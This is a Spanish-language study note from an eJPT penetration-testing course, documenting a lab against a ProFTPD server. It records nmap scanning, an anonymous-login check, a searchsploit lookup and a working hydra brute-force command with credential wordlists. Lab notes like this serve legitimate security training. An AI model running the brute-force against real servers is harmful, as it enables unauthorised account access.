---
title: "Laboratorio: FTP (Linux)"
aliases:
  - "FTP"
  - "FTP Unix Lab"
  - "eJPT - Laboratorio FTP Linux"
course: eJPT
module: "2. Host & Network Penetration Testing"
type: lab
tags:
  - ine/ejpt/linux/ftp
  - ine/ejpt/bruteforce
  - tipo/lab
lang: es
---

# 🔬 FTP

[eJPT - PTSv2](../../../README.md) / [2. Host & Network Penetration Testing](../../README.md) / [Ataques a Sistemas/Hosts](../../1-system-attack.md) / [Ataques en Linux](../linux-attacks.md) / **FTP**

## Laboratorio 1

> [!example] [ProFTP Recon: Basics](https://attackdefense.com/challengedetails?cid=518)
> - IP objetivo: `192.209.45.3`
> - **Fuerza bruta** contra servidor [ProFTP](http://www.proftpd.org/)
> - La **enumeración, fuerza bruta con nmap y flags** ya se cubrieron en este [laboratorio de enumeración FTP](../../../assessment-methodologies/3-enumeration/ftp-enum.md)

```bash
nmap -sV 192.209.45.3
```

```
21/tcp open  ftp  ProFTPD 1.3.5a
```

- Comprobar el inicio de sesión anónimo (*anonymous login*) y vulnerabilidades inherentes

```bash
ftp 192.209.45.3
# El inicio de sesión anónimo falló
```

```
ls -al /usr/share/nmap/scripts | grep ftp-*
```

![](assets/image-20230319162253807.png)

```bash
searchsploit ProFTPD
# Comprobar exploits para la versión específica
```

### Fuerza Bruta (Brute-Force)

```bash
hydra -L /usr/share/metasploit-framework/data/wordlists/common_users.txt -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt 192.209.45.3 -t 4 ftp
```

![](assets/image-20230319162826368.png)

- Intentar conectar mediante FTP con las credenciales encontradas y recuperar la flag de cada usuario:

```bash
ftp 192.209.45.3
```

------
